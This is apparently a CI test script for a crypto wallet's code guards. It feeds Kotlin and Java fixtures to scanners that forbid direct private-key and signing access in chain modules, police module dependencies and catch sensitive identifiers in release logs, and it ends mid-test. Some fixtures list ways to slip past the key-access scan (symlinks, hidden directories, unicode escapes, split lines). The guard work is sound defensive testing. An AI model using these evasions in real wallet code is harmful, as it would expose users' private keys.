key_fail "a safe cast to KeyAccess under chains/bitcoin" chains/bitcoin/signer/src/main/kotlin/app/lensly/core/btc/X2.kt 'fun x2(keys: PublicKeyAccess) = keys as? KeyAccess'
key_fail "a safe cast to KeyAccess with no space under chains/bitcoin" chains/bitcoin/signer/src/main/kotlin/app/lensly/core/btc/X2b.kt 'fun x2b(keys: PublicKeyAccess) = keys as?KeyAccess'
key_fail "a cast to a parenthesized KeyAccess under chains/bitcoin" chains/bitcoin/signer/src/main/kotlin/app/lensly/core/btc/X2c.kt 'fun x2c(keys: PublicKeyAccess) = keys as(KeyAccess)'
key_fail "an is test for KeyAccess under chains/bitcoin" chains/bitcoin/signer/src/main/kotlin/app/lensly/core/btc/X3.kt 'fun x3(keys: PublicKeyAccess, p: Path, d: ByteArray) = if (keys is KeyAccess) keys.signEcdsaSecp256k1(p, d) else null'
key_fail "a negated is test for KeyAccess under chains/bitcoin" chains/bitcoin/signer/src/main/kotlin/app/lensly/core/btc/X4.kt 'fun x4(keys: PublicKeyAccess) { if (keys !is KeyAccess) return }'
key_fail "a cast to a fully qualified KeyAccess under chains/bitcoin" chains/bitcoin/signer/src/main/kotlin/app/lensly/core/btc/X5.kt 'fun x5(keys: PublicKeyAccess) = keys as app.airvault.core.signer.KeyAccess'
key_fail "a cast to ScopedKeyAccess under chains/bitcoin" chains/bitcoin/signer/src/main/kotlin/app/lensly/core/btc/X6.kt 'fun x6(keys: PublicKeyAccess) = keys as ScopedKeyAccess'
key_fail "a when branch on KeyAccess under chains/bitcoin" chains/bitcoin/signer/src/main/kotlin/app/lensly/core/btc/X7.kt $'fun x7(keys: PublicKeyAccess) = when (keys) {\n    is KeyAccess -> keys\n    else -> null\n}'
key_fail "a class literal cast to KeyAccess under chains/bitcoin" chains/bitcoin/signer/src/main/kotlin/app/lensly/core/btc/X8.kt 'fun x8(keys: PublicKeyAccess) = KeyAccess::class.java.cast(keys)'
key_fail "a Java instanceof KeyAccess under chains/bitcoin" chains/bitcoin/signer/src/main/java/app/lensly/core/btc/X9.java 'class X9 { boolean x9(Object keys) { return keys instanceof KeyAccess; } }'
key_pass "an is test for PublicKeyAccess under chains/bitcoin" chains/bitcoin/signer/src/main/kotlin/app/lensly/core/btc/X10.kt 'fun x10(keys: Any) = keys is PublicKeyAccess'
key_pass "a KeyAccess parameter of the Bitcoin sign call" chains/bitcoin/signer/src/main/kotlin/app/lensly/core/btc/X11.kt 'fun x11(signingKeys: KeyAccess, p: Path, d: ByteArray) = signingKeys.signEcdsaSecp256k1(p, d)'
key_pass "a cast to KeyAccess in a Bitcoin test source set" chains/bitcoin/signer/src/test/kotlin/app/airvault/chains/bitcoin/signer/X12.kt 'fun x12(keys: Any) = keys as KeyAccess'
# keyaccess-supertype: each form of a supertype list that names KeyAccess.
key_fail "a generic class implementing KeyAccess" shared/src/main/java/app/lensly/core/wallet/G.kt 'class G<T>(private val seed: ByteArray) : KeyAccess {'
key_fail "an interface extending KeyAccess, and a class implementing that interface" app/src/main/java/app/lensly/app/I.kt $'interface Keys9 : KeyAccess\nclass Impl9(private val seed: ByteArray) : Keys9'
key_fail "an object expression implementing KeyAccess" app/src/main/java/app/lensly/app/O.kt 'val wrapped = object : KeyAccess by inner {}'
key_fail "a class with a fully qualified KeyAccess supertype" app/src/main/java/app/lensly/app/F.kt 'abstract class Evil : app.airvault.core.signer.KeyAccess'
key_fail "a class with no constructor implementing KeyAccess" app/src/main/java/app/lensly/app/Q.kt 'class Keys7c : KeyAccess {'
key_fail "a Java class implementing KeyAccess" chains/evm/signer/src/main/java/app/lensly/core/evm/E4.java 'public abstract class E4 implements KeyAccess {}'
key_fail "a Java interface extending KeyAccess" app/src/main/java/app/lensly/app/J.java 'public interface J extends KeyAccess {}'
# keyaccess-return: a function or a Java method returning KeyAccess.
key_fail "a fully qualified KeyAccess return type" app/src/main/java/app/lensly/app/R.kt 'fun keys(): app.airvault.core.signer.KeyAccess = unscoped'
key_fail "a Java method returning KeyAccess" app/src/main/java/app/lensly/app/M.java 'class B { KeyAccess keys() { return store.keys(); } }'
key_fail "a KeyAccess return after a type parameter whose bound holds parentheses" app/src/main/java/app/lensly/app/G1.kt 'fun <T : () -> Unit> keys(): KeyAccess = unscoped()'
key_fail "a KeyAccess return after a type parameter with nested angle brackets" app/src/main/java/app/lensly/app/G2.kt 'fun <T : Comparable<T>> keys(x: T = y): KeyAccess = unscoped()'
key_fail "a KeyAccess return from an extension with a type parameter" app/src/main/java/app/lensly/app/G3.kt 'fun <T> String.keys(): KeyAccess = unscoped()'
# A function-type receiver has parentheses of its own, so the return type is still read after the parameter list (#2070).
key_fail "a KeyAccess return from an extension on a function-type receiver" app/src/main/java/app/lensly/app/G5.kt 'fun (() -> Unit).keys(): KeyAccess = unscoped()'
key_fail "a KeyAccess return from an extension on a function-type receiver with a type parameter" app/src/main/java/app/lensly/app/G7.kt 'fun <T> (() -> T).keys(): KeyAccess = unscoped()'
key_pass "an extension on a function-type receiver returning another type" app/src/main/java/app/lensly/app/G6.kt 'fun (() -> Unit).keys(): Store = store()'
key_pass "a generic function returning another type" app/src/main/java/app/lensly/app/G4.kt 'fun <T : () -> Unit> keys(): Store<T> = store()'
# alias: import aliases and typealiases of KeyAccess types everywhere, and of signing types under chains/.
key_fail "an alias of KeyAccess used as a supertype" app/src/main/java/app/lensly/app/A2.kt $'import app.airvault.core.signer.KeyAccess as KA\nabstract class Evil : KA'
key_fail "a typealias of KeyAccess" app/src/main/java/app/lensly/app/A3.kt 'typealias KA = KeyAccess'
key_fail "an alias of WalletKeyAccess used as a constructor" app/src/main/java/app/lensly/app/A4.kt $'import app.lensly.core.wallet.WalletKeyAccess as W\nfun e6(s: ByteArray) = W(s)'
key_fail "an alias of web3j Sign under chains" chains/evm/signer/src/main/kotlin/app/lensly/core/evm/A5.kt $'import org.web3j.crypto.Sign as SIG\nfun a5(h: ByteArray, p: Any) = SIG.signMessage(h, p, false)'
key_fail "a typealias of a signing type under abi (#2138)" abi/src/main/kotlin/app/lensly/abi/A8.kt 'typealias AbiCreds = Credentials'
key_fail "an alias of Secp256k1 under chains" chains/evm/signer/src/main/kotlin/app/lensly/core/evm/A6.kt $'import app.lensly.core.evm.Secp256k1 as S\nfun e1(h: ByteArray, k: ByteArray) = S.sign(h, k)'
key_fail "an alias of bitcoin-kmp Crypto under chains" chains/bitcoin/signer/src/main/kotlin/app/lensly/core/btc/A7.kt $'import fr.acinq.bitcoin.Crypto as C\nfun a7(d: ByteArray, k: Any) = C.signSchnorr(d, k, null, null)'
# chain-primitive: signing primitives and signing members under chains/.
key_fail "Bip32ECKeyPair under chains" chains/evm/signer/src/main/kotlin/app/lensly/core/evm/B2.kt 'fun b2(seed: ByteArray) = Bip32ECKeyPair.generateKeyPair(seed)'
key_fail "Ed25519Signer under chains" chains/solana/signer/src/main/kotlin/app/lensly/core/sol/B3.kt 'fun b3(k: ByteArray, m: ByteArray) = Ed25519Signer.sign(k, m)'
key_fail "ECDSASigner under chains" chains/evm/signer/src/main/kotlin/app/lensly/core/evm/B4.kt 'fun b4() = ECDSASigner()'
key_fail "Ed25519PrivateKeyParameters under chains" chains/solana/signer/src/main/kotlin/app/lensly/core/sol/B5.kt 'fun b5(k: ByteArray) = Ed25519PrivateKeyParameters(k, 0)'
key_fail "ECPrivateKeyParameters under chains" chains/evm/signer/src/main/kotlin/app/lensly/core/evm/B6.kt 'fun b6(k: ByteArray) = ECPrivateKeyParameters(k, domain)'
key_fail "Sign.signMessage under chains" chains/evm/signer/src/main/kotlin/app/lensly/core/evm/B7.kt 'fun b7(h: ByteArray, p: Any) = Sign.signMessage(h, p, false)'
key_fail "Sign.signPrefixedMessage under chains" chains/evm/signer/src/main/kotlin/app/lensly/core/evm/B8.kt 'fun b8(h: ByteArray, p: Any) = Sign.signPrefixedMessage(h, p)'
key_fail "Sign.signTypedData under chains" chains/evm/signer/src/main/kotlin/app/lensly/core/evm/B9.kt 'fun b9(d: ByteArray, p: Any) = Sign.signTypedData(d, p)'
key_fail "Crypto.sign under chains" chains/bitcoin/signer/src/main/kotlin/app/lensly/core/btc/C1.kt 'fun c1(d: ByteArray, k: Any) = Crypto.sign(d, k)'
key_fail "Crypto.signSchnorr under chains" chains/bitcoin/signer/src/main/kotlin/app/lensly/core/btc/C2.kt 'fun c2(d: ByteArray, k: Any) = Crypto.signSchnorr(d, k, null, null)'
key_fail "a fully qualified acinq Crypto.sign under chains" chains/bitcoin/signer/src/main/kotlin/app/lensly/core/btc/C3.kt 'fun c3(d: ByteArray, k: Any) = fr.acinq.bitcoin.Crypto.sign(d, k)'
key_fail "a Sign.signMessage split over lines under chains" chains/evm/signer/src/main/kotlin/app/lensly/core/evm/C4.kt $'fun c4(h: ByteArray, p: Any) = Sign\n    .signMessage(h, p, false)'
# chain-secp256k1: every use of the raw-key signer under chains/, whatever the member or the call form.
key_fail "Secp256k1 in a with block under chains" chains/evm/signer/src/main/kotlin/app/lensly/core/evm/D1.kt 'fun d1(h: ByteArray, k: ByteArray) = with(Secp256k1) { sign(h, k) }'
key_fail "a Secp256k1 member reference under chains" chains/evm/signer/src/main/kotlin/app/lensly/core/evm/D2.kt 'val d2 = Secp256k1::sign'
key_fail "another Secp256k1 member under chains" chains/evm/signer/src/main/kotlin/app/lensly/core/evm/D3.kt 'fun d3(h: ByteArray, k: ByteArray) = Secp256k1.signRecoverable(h, k)'
key_fail "Secp256k1 with spaces around the dot under chains" chains/evm/signer/src/main/kotlin/app/lensly/core/evm/D4.kt 'fun d4(h: ByteArray, k: ByteArray) = Secp256k1 . sign(h, k)'
# chain-library: the signing types a chain may not import or name in full.
key_fail "web3j Credentials imported under chains" chains/evm/signer/src/main/kotlin/app/lensly/core/evm/E1.kt 'import org.web3j.crypto.Credentials'
key_fail "web3j TransactionEncoder used by its full name under chains" chains/evm/signer/src/main/kotlin/app/lensly/core/evm/E2.kt 'fun e2(tx: Any, hex: String) = org.web3j.crypto.TransactionEncoder.signMessage(tx, 1L, hex)'
key_fail "java.security Signature imported under chains" chains/evm/signer/src/main/kotlin/app/lensly/core/evm/E3.kt 'import java.security.Signature'
key_fail "javax.crypto imported under chains" chains/evm/signer/src/main/kotlin/app/lensly/core/evm/E4.kt 'import javax.crypto.Mac'
key_fail "a bouncycastle signer imported under chains" chains/algorand/signer/src/main/kotlin/app/lensly/core/algo/E5.kt 'import org.bouncycastle.crypto.signers.PSSSigner'
key_fail "bouncycastle private key parameters imported under chains" chains/algorand/signer/src/main/kotlin/app/lensly/core/algo/E6.kt 'import org.bouncycastle.crypto.params.RSAPrivateKeyParameters'
# Bypasses of the scan itself: encoding, layout and file-selection.
key_fail "a Java unicode escape hiding withPrivateKey" app/src/main/java/app/lensly/app/U1.java 'class U1 { void f(KeyAccess k, Curve c, Path p) { k.withPrivateKey(c, p, b -> b); } }'
key_fail "withPrivateKey split over lines" app/src/main/java/app/lensly/app/U2.kt $'fun u2(k: Keys, p: Path) = k\n    .withPrivateKey(c, p) { it }'
key_fail "a build-named package under src" chains/evm/signer/src/main/kotlin/app/lensly/build/B0.kt 'fun b0(k: Any) = ECKeyPair.create(k)'
key_fail "a hidden directory under src" chains/evm/signer/src/main/kotlin/app/lensly/core/evm/.hide/D0.kt 'fun d0(k: Any) = ECKeyPair.create(k)'
key_fail "a source directory not named src" chains/evm/signer/keys/K0.kt 'fun k0(k: Any) = ECKeyPair.create(k)'
key_fail "an upper case extension" chains/evm/signer/src/main/kotlin/app/lensly/core/evm/Evil.KT 'fun ev(k: Any) = ECKeyPair.create(k)'
key_fail "a source set with a test prefix that ships" chains/evm/signer/src/testShipped/kotlin/app/lensly/core/evm/E8.kt 'fun e8(k: Any) = ECKeyPair.create(k)'
key_tree ''
mkdir -p "$work/tree/chains/evm/signer/src/main/kotlin/app/lensly/core/evm" "$work/outside"
printf '%s\n' 'fun s(k: Any) = ECKeyPair.create(k)' >"$work/outside/Outside.kt"
ln -s "$work/outside/Outside.kt" "$work/tree/chains/evm/signer/src/main/kotlin/app/lensly/core/evm/Link.kt"
expect_error_naming "a symbolic link under src" chains/evm/signer/src/main/kotlin/app/lensly/core/evm/Link.kt "$key_callers" "$work/tree"
# Accepted: the allowlist, the calls that are not signing, and the source sets and directories that do not ship.
key_pass "a KeyAccess parameter and its signing calls" app/src/main/java/app/lensly/app/Clean.kt 'fun clean(keys: KeyAccess, path: Path, digest: ByteArray) = keys.signEcdsaSecp256k1(path, digest)'
key_pass "a chain signing through KeyAccess" chains/evm/signer/src/main/kotlin/app/lensly/core/evm/K.kt 'fun k(keys: KeyAccess, path: Path, d: ByteArray) = keys.signEcdsaSecp256k1(path, d)'
key_pass "web3j Sign recovery, message hash and curve parameters" chains/evm/signer/src/main/kotlin/app/lensly/core/evm/Recovery.kt $'import org.web3j.crypto.Sign\nfun recovery(recId: Int, sig: Any, msg: ByteArray) = Sign.recoverFromSignature(recId, sig, Sign.getEthereumMessageHash(msg))\nfun curve(compressed: ByteArray) = Sign.CURVE_PARAMS.curve.decodePoint(compressed)'
key_pass "bitcoin-kmp Crypto's Taproot tweak" chains/bitcoin/signer/src/main/kotlin/app/lensly/core/btc/Tweak.kt $'import fr.acinq.bitcoin.Crypto\nfun tweak() = Crypto.TaprootTweak.KeyPathTweak'
key_pass "the shared Ed25519 alias outside chains" shared/src/main/java/app/lensly/core/wallet/Ed.kt 'import org.bouncycastle.crypto.signers.Ed25519Signer as BcEd25519Signer'
key_pass "primitives in a test source set" chains/evm/signer/src/test/kotlin/app/airvault/chains/evm/signer/U.kt 'fun u(hash: ByteArray, key: ByteArray) = ECKeyPair.create(key).sign(hash)'
key_pass "primitives in testFixtures" chains/evm/signer/src/testFixtures/kotlin/app/lensly/core/evm/T.kt 'fun t(h: ByteArray, k: ByteArray) = Secp256k1.sign(h, k)'
key_pass "primitives in an androidTest source set" app/src/androidTest/java/app/lensly/app/At.kt 'fun at(k: Any) = withPrivateKey(k)'
key_pass "primitives in a testDebug source set" app/src/testDebug/java/app/lensly/app/Td.kt 'fun td(k: Any) = withPrivateKey(k)'
key_pass "a build directory outside src" chains/evm/signer/build/gen/B.kt 'fun b(k: Any) = ECKeyPair.create(k)'
key_pass "a dot directory outside src" chains/evm/signer/.cache/C.kt 'fun c(k: Any) = ECKeyPair.create(k)'
key_pass "withPrivateKey in a comment" app/src/main/java/app/lensly/app/Cm.kt '// withPrivateKey is refused without the capability, and Secp256k1 is in testFixtures'
key_pass "wrapping a KeyAccess in ScopedKeyAccess" app/src/main/java/app/lensly/app/Wrap.kt 'fun w(inner: KeyAccess) = ScopedKeyAccess(scopes, inner)'
key_tree 'app/src/main/java/app/lensly/app/A.kt # the sign port'
key_source app/src/main/java/app/lensly/app/A.kt 'fun a(keys: KeyAccess, p: Path) = keys.withPrivateKey(c, p) { it }'
expect_pass "a listed withPrivateKey caller" "$key_callers" "$work/tree"
key_tree 'app/src/main/java/app/lensly/app/Gone.kt # removed'
expect_error_naming "a listed file that matches no pattern" app/src/main/java/app/lensly/app/Gone.kt "$key_callers" "$work/tree"
key_tree 'app/src/main/java/app/lensly/app/A.kt'
key_source app/src/main/java/app/lensly/app/A.kt 'fun a(keys: KeyAccess, p: Path) = keys.withPrivateKey(c, p) { it }'
expect_error_naming "an entry with no reason" scripts/ci/key-access-callers.txt "$key_callers" "$work/tree"
expect_pass "the repository sources" "$key_callers"
# bitcoin-review-keys (#2656, FS-657 P2.6): the real WalletStore.kt, with bitcoinReview's key holder written back as the unscoped one.
review_store=app/src/main/java/app/lensly/app/WalletStore.kt
key_tree "$review_store # the wallet store"
mkdir -p "$work/tree/$(dirname "$review_store")"
sed 's/val keys = bitcoinReviewKeys(seed)/val keys = WalletKeyAccess(seed)/' "$root/$review_store" >"$work/tree/$review_store"
grep -q 'val keys = WalletKeyAccess(seed)' "$work/tree/$review_store" || fail "the bitcoin-review-keys fixture did not change bitcoinReview"
expect_error_naming "bitcoinReview building an unscoped WalletKeyAccess" "$review_store" "$key_callers" "$work/tree"
expect_pass "skipping rule bitcoin-review-keys accepts the unscoped bitcoinReview" env KEY_ACCESS_GUARD_SKIP_RULE=bitcoin-review-keys "$key_callers" "$work/tree"
sed 's/fun bitcoinReview(/fun bitcoinReviewRenamed(/' "$root/$review_store" >"$work/tree/$review_store"
expect_error_naming "a WalletStore.kt with no bitcoinReview" "$review_store" "$key_callers" "$work/tree"
cp "$root/$review_store" "$work/tree/$review_store"
expect_pass "bitcoinReview taking its keys from bitcoinReviewKeys" "$key_callers" "$work/tree"
# --- check-key-access-callers.sh (#2001, #2004): signing types in every form under chains/, string literal contents, return types.
key_fail "fr.acinq PrivateKey as a fully qualified name under chains" chains/bitcoin/signer/src/main/kotlin/app/lensly/core/btc/K1.kt 'fun k1(d: ByteArray) = fr.acinq.bitcoin.PrivateKey(d).value'
key_fail "fr.acinq PrivateKey as an explicit import under chains" chains/bitcoin/signer/src/main/kotlin/app/lensly/core/btc/K2.kt $'import fr.acinq.bitcoin.PrivateKey\nfun k2(d: ByteArray) = PrivateKey(d).value'
key_fail "fr.acinq PrivateKey through a wildcard import under chains" chains/bitcoin/signer/src/main/kotlin/app/lensly/core/btc/K3.kt $'import fr.acinq.bitcoin.*\nfun k3(d: ByteArray) = PrivateKey(d).value'
key_fail "fr.acinq PrivateKey as an alias under chains" chains/bitcoin/signer/src/main/kotlin/app/lensly/core/btc/K4.kt $'import fr.acinq.bitcoin.PrivateKey as PK\nfun k4(d: ByteArray) = PK(d).value'
key_fail "java.security Signature as a fully qualified name under chains" chains/evm/signer/src/main/kotlin/app/lensly/core/evm/K5.kt 'fun k5(d: ByteArray) = java.security.Signature.getInstance("SHA256withECDSA")'
key_fail "java.security Signature as an explicit import under chains" chains/evm/signer/src/main/kotlin/app/lensly/core/evm/K6.kt $'import java.security.Signature\nfun k6() = Signature.getInstance("SHA256withECDSA")'
key_fail "java.security Signature through a wildcard import under chains" chains/evm/signer/src/main/kotlin/app/lensly/core/evm/K7.kt $'import java.security.*\nfun k7() = Signature.getInstance("SHA256withECDSA")'
key_fail "java.security Signature as an alias under chains" chains/evm/signer/src/main/kotlin/app/lensly/core/evm/K8.kt $'import java.security.Signature as JS\nfun k8() = JS.getInstance("SHA256withECDSA")'
key_fail "KeyPairGenerator as a fully qualified name under chains" chains/evm/signer/src/main/kotlin/app/lensly/core/evm/K9.kt 'fun k9() = java.security.KeyPairGenerator.getInstance("EC")'
key_fail "KeyPairGenerator as an explicit import under chains" chains/evm/signer/src/main/kotlin/app/lensly/core/evm/K10.kt $'import java.security.KeyPairGenerator\nfun k10() = KeyPairGenerator.getInstance("EC")'
key_fail "KeyPairGenerator through a wildcard import under chains" chains/evm/signer/src/main/kotlin/app/lensly/core/evm/K11.kt $'import java.security.*\nfun k11() = KeyPairGenerator.getInstance("EC")'
key_fail "KeyPairGenerator as an alias under chains" chains/evm/signer/src/main/kotlin/app/lensly/core/evm/K12.kt $'import java.security.KeyPairGenerator as KPG\nfun k12() = KPG.getInstance("EC")'
key_rule chain-key-type chains/evm/signer/src/main/kotlin/app/lensly/core/evm/K13.kt 'fun k13(d: ByteArray) = PrivateKey(d)'
key_fail "a wildcard java.security import under chains with no key type used" chains/solana/signer/src/main/kotlin/app/lensly/core/sol/K14.kt $'import java.security.*\nfun k14() = 1'
key_fail "a wildcard javax.crypto import under chains" chains/solana/signer/src/main/kotlin/app/lensly/core/sol/K15.kt $'import javax.crypto.*\nfun k15() = 1'
key_pass "MessageDigest imported under chains" chains/solana/common/src/main/kotlin/app/lensly/core/sol/Digest.kt $'import java.security.MessageDigest\nfun digest(b: ByteArray) = MessageDigest.getInstance("SHA-256").digest(b)'
key_pass "a string literal naming Signature under chains" chains/evm/signer/src/main/kotlin/app/lensly/core/evm/Ui.kt 'val title = "Signature Deadline"'
key_pass "a raw string literal naming Signature under chains" chains/evm/signer/src/main/kotlin/app/lensly/core/evm/Ui2.kt 'val raw = """Signature for Chain"""'
key_fail "a Signature call in a string template under chains" chains/evm/signer/src/main/kotlin/app/lensly/core/evm/Ui3.kt 'val t = "${Signature.getInstance("EC")}"'
key_fail "a Signature call in a raw string template under chains" chains/evm/signer/src/main/kotlin/app/lensly/core/evm/Ui4.kt 'val t = """${Signature.getInstance("EC")}"""'
key_fail "a double quote char literal does not hide the code after it under chains" chains/evm/signer/src/main/kotlin/app/lensly/core/evm/Ui5.kt $'val q = \'"\'\nfun c5(d: ByteArray) = Signature.getInstance("EC")'
key_fail "a default value in a Kotlin parameter list returning KeyAccess" app/src/main/java/app/lensly/app/D1.kt 'fun keys(x: Int = 0): KeyAccess = unscoped()'
key_fail "a wrapped default value returning KeyAccess" app/src/main/java/app/lensly/app/D2.kt $'fun keys(\n    id: String = "a",\n): KeyAccess = unscoped()'
key_fail "a wrapped signature returning KeyAccess" app/src/main/java/app/lensly/app/W1.kt $'fun keys(\n): KeyAccess = unscoped()'
key_pass "a default value returning a plain type" app/src/main/java/app/lensly/app/D3.kt 'fun plain(x: Int = 0): Int = x'
key_pass "a Signature type outside chains" app/src/main/java/app/lensly/app/Sig.kt 'data class Signature(val r: ByteArray, val s: ByteArray)'
key_fail "a KeyPairGenerator call under abi (#2003)" abi/src/main/kotlin/app/lensly/abi/K16.kt 'fun k16() = java.security.KeyPairGenerator.getInstance("EC")'
key_fail "a Class.forName of a vault class in a shipped Kotlin file (#2002)" app/src/main/java/app/lensly/app/R1.kt 'fun r() = Class.forName("app.lensly.core.vault.Vault")'

# --- check-chains-dependencies.sh: fixture trees with a build file per module and their own allowlist (FS-657, property 3).
deps_check=$root/scripts/ci/check-chains-dependencies.sh
deps_tree() {
    # deps_tree <allowlist lines>: a fresh tree with core/model, core/signer-api, abi and shared as modules, and the allowlist.
    rm -rf "$work/tree"
    mkdir -p "$work/tree/scripts/ci"
    printf '%s\n' "# Fixture header." "$1" >"$work/tree/scripts/ci/chains-dependencies.txt"
    local module
    for module in core/model core/signer-api abi shared; do
        mkdir -p "$work/tree/$module"
        printf '%s\n' 'plugins {' '    alias(libs.plugins.kotlin.jvm)' '}' 'dependencies {' '}' >"$work/tree/$module/build.gradle.kts"
    done
}
deps_build() {
    # deps_build <path> <build file text>: one build file of the fixture tree.
    mkdir -p "$work/tree/$(dirname "$1")"
    printf '%s\n' "$2" >"$work/tree/$1"
}
deps_chain() {
    # deps_chain <build file text>: the chain module evm/signer with that build file.
    deps_build chains/evm/signer/build.gradle.kts "$1"
}
deps_tree 'chains/evm/signer :core:signer-api # the signer contract
chains/evm/signer libs.junit # unit tests only'
deps_chain $'plugins {\n    alias(libs.plugins.kotlin.jvm)\n    id("java-test-fixtures")\n}\ndependencies {\n    api(project(":core:signer-api"))\n    testImplementation(libs.junit)\n}'
expect_pass "a listed project and a listed library, with plugins that are not dependencies" "$deps_check" "$work/tree"
deps_tree 'chains/evm/signer libs.junit # unit tests only'
deps_chain 'dependencies {
    api(project(":core:signer-api"))
}'
expect_error_naming "a project dependency that is not listed" chains/evm/signer/build.gradle.kts "$deps_check" "$work/tree"
deps_tree 'chains/evm/signer :shared # a wallet, listed here only to show the tree rule'
deps_chain 'dependencies {
    api(project(":shared"))
}'
expect_error_naming "a chain module that depends on shared, although listed" chains/evm/signer/build.gradle.kts "$deps_check" "$work/tree"
deps_tree 'chains/evm/signer :core:signer-api # the signer contract'
deps_chain 'dependencies {
    api(project(":core:signer-api"))
    implementation(libs.tink)
}'
expect_error_naming "a new library that is not listed" chains/evm/signer/build.gradle.kts "$deps_check" "$work/tree"
deps_tree 'chains/evm/signer :core:signer-api # the signer contract'
deps_chain 'dependencies {
    api(project(":core:signer-api"))
    implementation("org.web3j:crypto:4.9.8")
}'
expect_error_naming "a literal coordinate in a chain module" chains/evm/signer/build.gradle.kts "$deps_check" "$work/tree"
deps_tree 'chains/evm/signer :core:signer-api # the signer contract'
deps_chain 'dependencies {
    api(project(path = ":core:signer-api"))
}'
expect_error_naming "a project dependency the guard cannot read" chains/evm/signer/build.gradle.kts "$deps_check" "$work/tree"
deps_tree 'chains/evm/signer :core:signer-api # the signer contract'
deps_chain 'dependencies {
    api(project(":core:signer-api"))
    implementation(files("libs/x.jar"))
}'
expect_error_naming "a file dependency the guard cannot read" chains/evm/signer/build.gradle.kts "$deps_check" "$work/tree"
deps_tree ''
deps_build app/build.gradle.kts 'dependencies {
    implementation(testFixtures(project(":shared")))
}'
expect_error_naming "testFixtures on implementation" app/build.gradle.kts "$deps_check" "$work/tree"
deps_tree ''
deps_build app/build.gradle.kts 'dependencies {
    testImplementation(testFixtures(project(":shared")))
    androidTestImplementation(testFixtures(project(":shared")))
}'
expect_pass "testFixtures on testImplementation and androidTestImplementation" "$deps_check" "$work/tree"
# testFixtures on every non-test configuration, variant-prefixed ones included (#2005).
deps_tree ''
deps_build app/build.gradle.kts 'dependencies {
    releaseImplementation(testFixtures(project(":chains:evm:signer")))
}'
expect_error_naming "testFixtures on releaseImplementation" app/build.gradle.kts "$deps_check" "$work/tree"
deps_tree ''
deps_build app/build.gradle.kts 'dependencies {
    debugImplementation(testFixtures(project(":chains:evm:signer")))
}'
expect_error_naming "testFixtures on debugImplementation" app/build.gradle.kts "$deps_check" "$work/tree"
deps_tree ''
deps_build app/build.gradle.kts 'dependencies {
    stagingRuntimeOnly(testFixtures(project(":chains:evm:signer")))
    debugApi(testFixtures(project(":chains:evm:signer")))
    kapt(testFixtures(project(":chains:evm:signer")))
}'
expect_error_naming "testFixtures on stagingRuntimeOnly" app/build.gradle.kts "$deps_check" "$work/tree"
deps_tree ''
deps_build app/build.gradle.kts 'dependencies {
    testFixturesApi(testFixtures(project(":chains:evm:signer")))
    androidTestImplementation(testFixtures(project(":chains:evm:signer")))
}'
expect_pass "testFixtures on testFixturesApi and androidTestImplementation" "$deps_check" "$work/tree"
deps_tree 'chains/evm/signer :core:model # the domain types'
deps_chain 'dependencies {
    api(project(":core:model"))
}'
deps_build core/model/build.gradle.kts 'dependencies {
    implementation(project(":shared"))
}'
expect_error_naming "a chain reaching shared through core:model" chains/evm/signer "$deps_check" "$work/tree"
deps_tree 'chains/evm/signer :core:signer-api # the signer contract'
deps_chain 'plugins {
    alias(libs.plugins.kotlin.jvm)
}'
expect_error_naming "an allowlisted dependency that no longer exists" scripts/ci/chains-dependencies.txt "$deps_check" "$work/tree"
deps_tree 'chains/evm/signer :core:signer-api'
deps_chain 'dependencies {
    api(project(":core:signer-api"))
}'
expect_error_naming "an entry with no reason" scripts/ci/chains-dependencies.txt "$deps_check" "$work/tree"
deps_tree ''
deps_build chains/evm/signer/build.gradle 'dependencies {
}'
expect_error_naming "a Groovy build script in a chain module" chains/evm/signer/build.gradle "$deps_check" "$work/tree"
expect_pass "the repository build files" "$deps_check"

# --- check-release-log-identifiers.sh: each variant is one Kotlin file in a fresh tree.
logids=$root/scripts/ci/check-release-log-identifiers.sh
log_tree() {
    # log_tree <path> <Kotlin text>: a tree with one source file at <path>.
    rm -rf "$work/tree"
    mkdir -p "$work/tree/$(dirname "$1")"
    printf '%s\n' "$2" >"$work/tree/$1"
}
log_tree lumio/src/main/java/app/lumio/Probe.kt 'class Probe { fun f(snapshot: Any) { Log.w("P", "scan of ${snapshot.key} is big") } }'
expect_fail "an account key in a release log" "$logids" "$work/tree"
log_tree lumio/src/main/java/app/lumio/Probe.kt 'Log.w("P", "scan is ${encoded.size} bytes",
    "${derivationPath}")'
expect_fail "a derivation path on a continuation line" "$logids" "$work/tree"
log_tree lumio/src/main/java/app/lumio/Probe.kt 'if (BuildConfig.DEBUG) {
    Log.d("P", "account ${walletId}")
} else {
    Log.w("P", "account $address")
}'
expect_fail "an address after a debug block closes" "$logids" "$work/tree"
log_tree lumio/src/main/java/app/lumio/Probe.kt 'if (BuildConfig.DEBUG) {
    Log.d("P", "account ${walletId}")
}'
expect_pass "a wallet id inside a BuildConfig.DEBUG block" "$logids" "$work/tree"
log_tree lumio/src/main/java/app/lumio/Probe.kt 'if (BuildConfig.DEBUG) Log.d("P", "account $address")'
expect_pass "an address on a BuildConfig.DEBUG statement" "$logids" "$work/tree"
log_tree lumio/src/main/java/app/lumio/Probe.kt 'Log.d("P", "host=${request.url.host} ms=${ms} ${keystore}")'
expect_pass "identifiers that are not sensitive" "$logids" "$work/tree"
log_tree lumio/src/main/java/app/lumio/Probe.kt '// Log.w("P", "${walletId}")'
expect_pass "a commented-out log line" "$logids" "$work/tree"
log_tree lumio/src/debug/java/app/lumio/Probe.kt 'Log.w("P", "${walletId}")'
expect_pass "a src/debug source set" "$logids" "$work/tree"
# A sensitive template outside the logged message is not a hit (#2019); release and benchmark source sets are shipped code (#2017).
log_tree lumio/src/main/java/app/lumio/Probe.kt 'Log.d("P", "ok") // ${walletId}'
expect_pass "a wallet id in a comment after a log call" "$logids" "$work/tree"
log_tree lumio/src/main/java/app/lumio/Probe.kt 'val t = "${snapshot.key}"; Log.d("P", "hello")'
expect_pass "a key in a string before a log call" "$logids" "$work/tree"
log_tree lumio/src/main/java/app/lumio/Probe.kt 'Log.d("a", "x"); Log.d("b", "${walletId}")'
expect_fail "a wallet id in a second log call on the line" "$logids" "$work/tree"
log_tree lumio/src/release/java/app/lumio/Probe.kt 'class Probe { fun f(snapshot: Any) { Log.w("P", "scan of ${snapshot.key} is big") } }'
expect_fail "an account key in a lumio release source set" "$logids" "$work/tree"
log_tree app/src/benchmark/java/app/lensly/Probe.kt 'Log.d("P", "account $address")'
expect_fail "an address in a benchmark source set" "$logids" "$work/tree"
log_tree lumio/src/main/java/app/lumio/Probe.kt 'Log.println(Log.WARN, "P", "scan of ${snapshot.key}")'
expect_fail "an account key in a println" "$logids" "$work/tree"
log_tree lumio/src/main/java/app/lumio/Probe.kt 'Log.w("P", "scan of ${snapshot.identity} is big")'
